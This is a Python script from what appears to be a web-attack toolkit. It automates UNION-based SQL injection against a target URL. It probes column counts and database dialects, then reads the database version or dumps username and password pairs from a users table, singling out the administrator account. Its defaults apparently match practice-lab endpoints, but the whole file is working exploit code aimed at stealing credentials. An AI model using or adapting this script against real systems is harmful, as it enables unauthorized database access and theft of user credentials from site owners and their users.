#!/usr/bin/env python3
from __future__ import annotations

import argparse
import re
import sys
from typing import Iterator

from ..client import Target, base_parser
from . import vectors
from .dialects import BY_NAME, CANDIDATES, Dialect

MARKER = "qZvq9"
PROBE = "colok"
SEP = "~|~"
MAX_COLUMNS = 10

_PAIR = re.compile(re.escape(MARKER) + "(.*?)" + re.escape(MARKER), re.S)


def _tag(dialect: Dialect, expr: str) -> str:
    return dialect.concat(f"'{MARKER}'", expr, f"'{MARKER}'")


def _clean(text: str) -> list[str]:
    return [c.strip() for c in _PAIR.findall(text) if "'" not in c and "&" not in c]


def _ranked(names: list[str], needle: str) -> list[str]:
    hits = [n for n in names if needle in n.lower()]
    hits.sort(key=lambda n: (not n.lower().startswith(needle), len(n)))
    return hits


def _send(target: Target, args: argparse.Namespace, dialect: Dialect, cols: list[str], tail: str = ""):
    payload = vectors.UNION.format(
        prefix=args.prefix, cols=",".join(cols), tail=tail, comment=dialect.comment,
    )
    return vectors.send(target, args, payload)


class _Union:
    def __init__(self, target: Target, args: argparse.Namespace, dialect: Dialect, ncols: int, col: int):
        self.target = target
        self.args = args
        self.dialect = dialect
        self.ncols = ncols
        self.col = col

    def rows(self, expr: str, src: str | None = None, where: str = "") -> list[str]:
        cols = ["NULL"] * self.ncols
        cols[self.col] = _tag(self.dialect, expr)
        tail = f" FROM {src}{where}" if src else self.dialect.from_dual
        return _clean(_send(self.target, self.args, self.dialect, cols, tail).text)

    def value(self, expr: str, src: str | None = None, where: str = "") -> str | None:
        got = self.rows(expr, src, where)
        return got[0] if got else None


def _fit(target: Target, args: argparse.Namespace, dialect: Dialect) -> _Union | None:
    ncols = None
    for n in range(1, MAX_COLUMNS + 1):
        if _send(target, args, dialect, ["NULL"] * n, dialect.from_dual).status_code == 200:
            ncols = n
            break
    if ncols is None:
        return None
    for i in range(ncols):
        cols = ["NULL"] * ncols
        cols[i] = _tag(dialect, f"'{PROBE}'")
        if PROBE in _clean(_send(target, args, dialect, cols, dialect.from_dual).text):
            return _Union(target, args, dialect, ncols, i)
    return None


def _fitted(target: Target, args: argparse.Namespace) -> Iterator[_Union]:
    candidates = [BY_NAME[args.dialect]] if args.dialect else CANDIDATES
    for dialect in candidates:
        u = _fit(target, args, dialect)
        if u is not None:
            yield u


def _report(u: _Union) -> None:
    print("dialect:", u.dialect.name)
    print("columns:", u.ncols, "text column:", u.col + 1)


def _do_version(u: _Union) -> bool:
    if u.dialect.version is None:
        return False
    version = u.value(u.dialect.version)
    if version is None:
        return False
    _report(u)
    print("version:", version)
    return True


def _harvest(u: _Union):
    tables = u.rows("table_name", u.dialect.tables_table)
    fallback = None
    for table in _ranked(tables, "users"):
        where = f" WHERE table_name='{table}'"
        cnames = u.rows("column_name", u.dialect.columns_table, where)
        user_cols = _ranked(cnames, "username") or _ranked(cnames, "user")
        pass_cols = _ranked(cnames, "password") or _ranked(cnames, "pass")
        for user_col in user_cols:
            for pass_col in pass_cols:
                pair = u.dialect.concat(user_col, f"'{SEP}'", pass_col)
                creds = [r.split(SEP, 1) for r in u.rows(pair, table) if SEP in r]
                if not creds:
                    continue
                result = (table, user_col, pass_col, creds)
                if any(name.lower() == "administrator" for name, _ in creds):
                    return result
                fallback = fallback or result
    return fallback


def _do_dump(u: _Union) -> bool:
    if u.dialect.tables_table is None:
        return False
    found = _harvest(u)
    if not found:
        return False
    table, user_col, pass_col, creds = found
    _report(u)
    print("users table:", table)
    print("columns:", user_col, "/", pass_col)
    for name, pw in creds:
        mark = "  <-- administrator" if name.lower() == "administrator" else ""
        print(f"  {name} : {pw}{mark}")
    return True


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("--path", default="/filter")
    ap.add_argument("--param", default="category")
    ap.add_argument("--prefix", default="'")
    ap.add_argument("--body")
    ap.add_argument("--tag", default="productId")
    ap.add_argument("--encode", choices=["none", "hex"], default="none")
    ap.add_argument("--content-type", dest="content_type", default="application/xml")
    ap.add_argument("--dialect", choices=sorted(BY_NAME))
    ap.add_argument("--mode", choices=["version", "dump"], default="dump")
    args = ap.parse_args()
    work = _do_version if args.mode == "version" else _do_dump
    with Target.from_url(args.url, session=args.session) as target:
        for u in _fitted(target, args):
            if work(u):
                return
    sys.exit("no dialect produced a working UNION; check injection point / --path / --param")


if __name__ == "__main__":
    main()
